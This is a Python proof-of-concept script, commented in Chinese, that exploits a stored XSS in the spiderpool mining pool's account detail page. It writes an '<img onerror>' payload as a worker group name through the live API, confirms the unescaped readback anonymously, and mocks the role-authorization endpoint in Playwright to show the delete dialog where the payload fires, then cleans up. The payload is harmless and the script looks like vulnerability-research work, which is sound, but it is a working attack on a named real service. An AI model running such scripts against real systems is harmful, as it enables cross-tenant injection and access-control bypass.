#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
spiderpool accountDetail 工人组删除确认框 stored XSS 复现脚本
------------------------------------------------------------------
链条：跨租户写入 workerGroupName -> 服务端零转义落库 -> 匿名可回读
      -> 受害端点击该组删除图标 -> i18n 组件 dangerouslySetInnerHTML 渲染 -> 执行

用法:
    python spiderpool_stored_xss_workergroup.py --jwt <TOKEN_LOGIN_JWT> --sub admin
    python spiderpool_stored_xss_workergroup.py --jwt ... --sub admin --cleanup-only --groupId 2185

依赖:
    pip install requests playwright && playwright install chromium

注意:
    * 只用我方测试会话 / 我方探针组名；跑完必须 cleanup（脚本默认会清理）。
    * 组名长度有限，载荷保持短小（实测 '<img src=x onerror=top.x=1>' 26 字符可落库）。
    * 本链的写入是「认证后跨租户」，回读是「匿名」，两段都要各自验证。
"""

import argparse
import json
import re
import sys
import time
import urllib.parse

import requests
import urllib3

urllib3.disable_warnings()

API = "https://api.spiderpool.com"
WEB = "https://www.spiderpool.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36")

# 可用载荷类：onerror 型（该 innerHTML 路径下 svg/onload 不派发 load）
PAYLOAD = '<img src=x onerror=top.x=1>'
MARK = "x onerror"  # 用于在页面里定位探针组行


def new_session(jwt: str) -> requests.Session:
    s = requests.Session()
    s.trust_env = False          # 绕过本机 TUN / 全局代理
    s.verify = False
    s.headers.update({
        "User-Agent": UA,
        "Accept": "application/json, text/plain, */*",
        "Cookie": "TOKEN_LOGIN=%s" % jwt,
        "Authorization": "Bearer %s" % jwt,
    })
    return s


def list_groups(coin: str, sub: str):
    """零凭据回读；注意参数名是驼峰 subAccount"""
    r = requests.get(
        f"{API}/v1/sp/hashrate/user/groupHashRateWorkerCountInfos",
        params={"coin": coin, "subAccount": sub},
        headers={"User-Agent": UA, "Accept": "application/json"},
        timeout=20, verify=False,
    )
    r.raise_for_status()
    return r.json()


def find_group(groups_json, name):
    for it in groups_json.get("data") or []:
        gi = it.get("groupInfo") or {}
        if gi.get("workerGroupName") == name:
            return it
    return None


def create_group(s, coin, sub, name):
    r = s.post(
        f"{API}/v1/worker/createWorkerGroup",
        data={"coin": coin, "subaccount": sub, "workerGroupName": name},
        headers={"Content-Type": "application/x-www-form-urlencoded;charset=UTF-8"},
        timeout=20,
    )
    print("[create] %s %s" % (r.status_code, r.text[:200]))
    return r


def delete_group(s, coin, sub, gid, name):
    r = s.post(
        f"{API}/v1/worker/deleteWorkerGroup",
        data={"coin": coin, "subaccount": sub,
              "workerGroupId": gid, "workerGroupName": name},
        headers={"Content-Type": "application/x-www-form-urlencoded;charset=UTF-8"},
        timeout=20,
    )
    print("[delete] %s %s" % (r.status_code, r.text[:200]))
    return r


def trigger(jwt, coin, sub, marker, force_owner=True):
    """打开后台页，点探针组的删除图标，判定弹窗内是否真执行"""
    from playwright.sync_api import sync_playwright

    url = f"{WEB}/accountDetail?coin={coin}&subaccount={sub}&tab=worker"
    result = {"url": url, "dialogExists": False, "dialogHTML": "",
              "escapedInHTML": None, "imgOnError": 0, "imgSrcX": 0,
              "x": None, "topX": None}

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        ctx = browser.new_context(user_agent=UA, ignore_https_errors=True)
        ctx.add_cookies([{
            "name": "TOKEN_LOGIN", "value": jwt,
            "domain": ".spiderpool.com", "path": "/",
        }])
        # 关键前置：否则前端把角色强制降级 VIEWER，组行不渲染编辑/删除图标
        ctx.add_init_script("try{localStorage.setItem('loginStatus','true')}catch(e){}")

        page = ctx.new_page()

        # 可选：仅当测试会话角色不足（getSubAccountAuth 返回 auth="all" -> VIEWER）时，
        # 用 route 把角色门改成 owner 以解锁图标；组数据必须走真实接口。
        if force_owner:
            def _auth(route):
                route.fulfill(
                    status=200,
                    content_type="application/json",
                    body=json.dumps({"code": "SUCCESS", "msg": None,
                                     "showErrorCode": None,
                                     "data": {"subaccount": sub, "auth": "owner"}}),
                )
            page.route(re.compile(r"/v1/sp/authorization/getSubAccountAuth"), _auth)

        real_groups = []
        def _log_groups(resp):
            try:
                if "groupHashRateWorkerCountInfos" in resp.url:
                    real_groups.append(resp.json())
            except Exception:
                pass
        page.on("response", _log_groups)

        page.goto(url, wait_until="networkidle", timeout=60000)
        time.sleep(3)

        # 定位含探针载荷的组行，点其 lucide trash 图标
        row = page.locator("tr", has_text=marker).first
        if row.count() == 0:
            # 有些实现不是 table，退化到文本容器
            row = page.locator("div", has_text=marker).first
        clicked = False
        try:
            icon = row.locator("svg.lucide-trash, svg[class*='trash']").first
            if icon.count() == 0:
                icon = row.locator("button").last
            icon.dispatch_event("pointerdown")
            icon.dispatch_event("mousedown")
            icon.dispatch_event("pointerup")
            icon.dispatch_event("mouseup")
            icon.dispatch_event("click")
            clicked = True
        except Exception as e:
            print("[!] click failed: %s" % e)

        time.sleep(2)
        dlg = page.locator("[role=dialog]").first
        if dlg.count() > 0:
            result["dialogExists"] = True
            html = dlg.inner_html()
            result["dialogHTML"] = html
            result["escapedInHTML"] = ("&lt;img" in html)
            result["imgOnError"] = page.evaluate(
                "document.querySelectorAll('[role=dialog] img[onerror]').length")
            result["imgSrcX"] = page.evaluate(
                "document.querySelectorAll('[role=dialog] img[src=\"x\"]').length")
            result["x"] = page.evaluate("window.x === undefined ? null : window.x")
            result["topX"] = page.evaluate("top.x === undefined ? null : top.x")
            try:
                page.screenshot(path="shot_dialog.png")
            except Exception:
                pass

        result["clicked"] = clicked
        result["groupsResponses"] = len(real_groups)
        if real_groups:
            g = find_group(real_groups[-1], PAYLOAD)
            result["groupSeenInRealResponse"] = bool(g)
            result["groupId"] = (g or {}).get("groupId")
        browser.close()

    return result


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--jwt", required=True)
    ap.add_argument("--coin", default="btc")
    ap.add_argument("--sub", default="admin")
    ap.add_argument("--cleanup-only", action="store_true")
    ap.add_argument("--groupId", type=int, default=None)
    ap.add_argument("--no-mock-role", action="store_true",
                    help="不 mock getSubAccountAuth（用真实 owner 会话时加）")
    a = ap.parse_args()

    s = new_session(a.jwt)

    if a.cleanup_only:
        if a.groupId is None:
            sys.exit("--cleanup-only 需要 --groupId")
        delete_group(s, a.coin, a.sub, a.groupId, PAYLOAD)
        print(json.dumps(find_group(list_groups(a.coin, a.sub), PAYLOAD),
                         ensure_ascii=False))
        return

    # 0) 基线路由：确认会话有效 + 目标子账号存在
    print("[baseline] create group ...")
    r = create_group(s, a.coin, a.sub, PAYLOAD)
    if r.status_code != 200:
        sys.exit("create failed, stop")

    # 1) 匿名回读，确认零转义落库
    data = list_groups(a.coin, a.sub)
    hit = find_group(data, PAYLOAD)
    print("[readback] hit=%s" % json.dumps(hit, ensure_ascii=False))
    if not hit:
        print("[!] 未回读到原始载荷：服务端可能过滤/转义，本链不成立")
        return
    gid = hit.get("groupId")

    # 2) 触发
    res = trigger(a.jwt, a.coin, a.sub, MARK,
                  force_owner=not a.no_mock_role)
    print("[trigger] " + json.dumps(res, ensure_ascii=False, indent=2))

    ok = (res["dialogExists"] and res["escapedInHTML"] is False
          and res["imgOnError"] >= 1 and res["x"] == 1)
    print("[VERDICT] %s" % ("EXECUTED (stored XSS confirmed)" if ok
                            else "NOT CONFIRMED - 查 loginStatus / 角色 / 图标渲染 / CSP"))

    # 3) 清理
    if gid is not None:
        delete_group(s, a.coin, a.sub, gid, PAYLOAD)
        left = find_group(list_groups(a.coin, a.sub), PAYLOAD)
        print("[cleanup] residue=%s" % json.dumps(left, ensure_ascii=False))


if __name__ == "__main__":
    main()